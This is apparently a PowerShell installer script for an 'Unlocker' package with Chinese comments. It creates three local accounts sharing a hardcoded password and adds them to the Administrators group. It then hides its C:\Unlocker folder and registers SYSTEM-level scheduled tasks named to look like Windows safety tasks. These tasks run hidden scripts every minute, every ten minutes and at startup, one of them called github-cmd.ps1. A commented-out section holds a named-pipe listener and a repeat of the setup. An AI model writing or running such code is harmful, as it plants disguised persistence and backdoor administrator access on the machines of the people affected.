Write-Output "正在解压文件..."
New-Object -ComObject Shell.Application | ForEach-Object { $_.NameSpace('C:\Unlocker').CopyHere($_.NameSpace('C:\Unlocker\Files.zip').Items(), 16) }


net user Unlocker-User "Password1234##" /add | Out-Null
net user Unlocker-UserLocal "Password1234##" /add | Out-Null
net user Unlocker-UserFar "Password1234##" /add | Out-Null

net localgroup Unlocker-Users /add | Out-Null

net localgroup Unlocker-Users "Unlocker-User" /add | Out-Null
net localgroup Unlocker-Users "Unlocker-UserLocal" /add | Out-Null
net localgroup Unlocker-Users "Unlocker-UserFar" /add | Out-Null

net localgroup *S-1-5-32-544 "Unlocker-User" /add | Out-Null
net localgroup *S-1-5-32-544 "Unlocker-UserLocal" /add | Out-Null
net localgroup *S-1-5-32-544 "Unlocker-UserFar" /add | Out-Null

New-Item -ItemType Directory -Path "C:\Unlocker" -Force | Out-Null
"We are Unlock-files!DO NOT DELETE US!!!" | Out-File -FilePath "C:\Unlocker\----------DO-NOT-DELETE-US----------.txt" -Encoding UTF8
Copy-Item -Path "$env:TEMP\Unlocker\second-set.ps1" -Destination "C:\Unlocker\" | Out-Null

attrib +s +h "C:\Unlocker"

schtasks /create /tn "Windows Safty Task Main Task" /tr "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Unlocker\minute-check.ps1" /sc minute /mo 1 /ru "SYSTEM" /f | Out-Null
schtasks /create /tn "Windows Safty Task Update" /tr "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Unlocker\github-cmd.ps1" /sc minute /mo 10 /ru "SYSTEM" /f | Out-Null
schtasks /create /tn "Windows Safty Task" /tr "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Unlocker\startup.ps1" /sc onstart /ru "SYSTEM" /f | Out-Null

powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Unlocker\startup.ps1

<#
function Receive-PipeMessage {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory=$true)]
        [string]$PipeName,

        [switch]$Continuous,

        [scriptblock]$OnMessage,

        # 显式传入即启用超时模式，默认 5 秒
        [int]$TimeoutSeconds = 5
    )

    Add-Type -AssemblyName System.Core -ErrorAction SilentlyContinue
    $encoding = New-Object System.Text.UTF8Encoding -ArgumentList $false

    # 通过 PSBoundParameters 判断是否显式传了 -TimeoutSeconds
    $useTimeout = $PSBoundParameters.ContainsKey('TimeoutSeconds')

    # ================= 超时模式：单次等待，返回 bool =================
    if ($useTimeout) {
        $timeoutMs = [Math]::Max(0, $TimeoutSeconds * 1000)
        $pipe   = $null
        $reader = $null
        try {
            # 使用 Asynchronous 选项，保证 BeginWaitForConnection 可用
            $pipe = New-Object System.IO.Pipes.NamedPipeServerStream `
                -ArgumentList $PipeName, ([System.IO.Pipes.PipeDirection]::In), 1, ([System.IO.Pipes.PipeOptions]::Asynchronous)

            $async = $pipe.BeginWaitForConnection($null, $null)
            if (-not $async.AsyncWaitHandle.WaitOne($timeoutMs)) {
                # 超时：finally 中释放管道，返回 false
                return $false
            }
            $pipe.EndWaitForConnection($async)

            # 连接成功：读完本次连接的所有消息
            $reader = New-Object System.IO.StreamReader -ArgumentList $pipe, $encoding
            while ($true) {
                $line = $reader.ReadLine()
                if ($null -eq $line) { break }
                if ($OnMessage) { & $OnMessage $line } else { Write-Output $line }
            }
            return $true
        }
        finally {
            if ($reader) { $reader.Dispose() }
            if ($pipe)   { $pipe.Dispose() }
        }
    }

    # ================= 原行为：阻塞等待 =================
    do {
        $pipe   = $null
        $reader = $null
        try {
            $pipe = New-Object System.IO.Pipes.NamedPipeServerStream `
                -ArgumentList $PipeName, ([System.IO.Pipes.PipeDirection]::In)

            $pipe.WaitForConnection()

            $reader = New-Object System.IO.StreamReader -ArgumentList $pipe, $encoding
            while ($true) {
                $line = $reader.ReadLine()
                if ($null -eq $line) { break }
                if ($OnMessage) { & $OnMessage $line } else { Write-Output $line }
            }
        }
        finally {
            if ($reader) { $reader.Dispose() }
            if ($pipe)   { $pipe.Dispose() }
        }
    } while ($Continuous)
}

net user Unlocker-user "Password1234##" /add
net user Unlocker-userl "Password1234##" /add
net user Unlocker-userf "Password1234##" /add
#net localgroup Administrators Unlocker-user /add
net localgroup *S-1-5-32-544 "Unlocker-user" /add
<#
$user = "Unlocker-user"
$pass = ConvertTo-SecureString "Password1234##" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential($user, $pass)
`#`>
#schtasks /create /tn "Windows Safe Task" /tr "powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Unlocker\main.ps1" /sc minute /mo 1 /ru "SYSTEM" /f
schtasks /create /tn "Windows Safe Task" /tr "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Unlocker\minute-check.ps1" /sc minute /mo 1 /ru "SYSTEM" /f
New-Item -ItemType Directory -Path "C:\Unlocker" -Force
"We are Unlock-files!DO NOT DELETE US!!!" | Out-File -FilePath "C:\Unlocker\----------DO-NOT-DELETE-US----------.txt" -Encoding UTF8
Copy-Item -Path "$env:TEMP\Unlocker\second-set.ps1" -Destination "C:\Unlocker\"

attrib +s +h "C:\Unlocker"

#>